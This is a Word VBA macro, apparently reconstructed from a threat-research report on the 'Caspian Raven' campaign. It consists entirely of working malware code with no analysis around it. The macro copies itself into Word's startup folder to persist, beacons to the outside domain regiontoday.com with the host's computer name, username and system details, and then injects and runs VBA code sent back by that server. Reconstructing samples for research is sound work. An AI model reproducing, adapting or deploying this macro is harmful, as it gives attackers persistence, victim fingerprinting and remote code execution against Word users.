' Reconstructed from Check Point Research Caspian Raven analysis (Figure 2 & text)
Sub AutoOpen()
    Dim tplPath As String
    tplPath = Application.StartupPath & "\word_update.dotm"
    ActiveDocument.SaveAs2 FileName:=tplPath, FileFormat:=wdFormatXMLTemplateMacroEnabled
    Application.OnTime Now + TimeValue("00:00:05"), "get_rss"
End Sub

Sub AutoExec()
    Application.OnTime Now + TimeValue("00:00:05"), "get_rss"
End Sub

Sub get_rss()
    On Error Resume Next
    Err.Clear
    Dim hosts(1) As String
    hosts(0) = "regiontoday.com"
    Dim link As String
    link = "https://" & hosts(0) & "/feed"
    Set xmlhttp = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    xmlhttp.Open "GET", link, True
    xmlhttp.setRequestHeader "humanity", userID
    xmlhttp.setRequestHeader "hardwareid", Environ("COMPUTERNAME")
    xmlhttp.setRequestHeader "userid", Environ("Username")
    xmlhttp.setRequestHeader "display", System.HorizontalResolution & "x" & System.VerticalResolution
    xmlhttp.setRequestHeader "locale", System.LanguageDesignation
    xmlhttp.setRequestHeader "ver", System.Version
    xmlhttp.setRequestHeader "proc", Environ("NUMBER_OF_PROCESSORS")
    xmlhttp.send
    Application.OnTime Now + TimeValue("00:00:05"), "get_response"
End Sub

Sub get_response()
    On Error Resume Next
    Dim resp As String
    resp = xmlhttp.responseText
    If Left(resp, 4) = "@--@" Then
        Dim parts() As String
        parts = Split(Mid(resp, 5), "|")
        Dim modName As String
        Dim procName As String
        modName = parts(0)
        procName = parts(1)
        Dim comp As Object
        Set comp = ActiveDocument.VBProject.VBComponents.Add(1)
        comp.Name = modName
        comp.CodeModule.AddFromString parts(2)
        Application.Run procName
    End If
End Sub
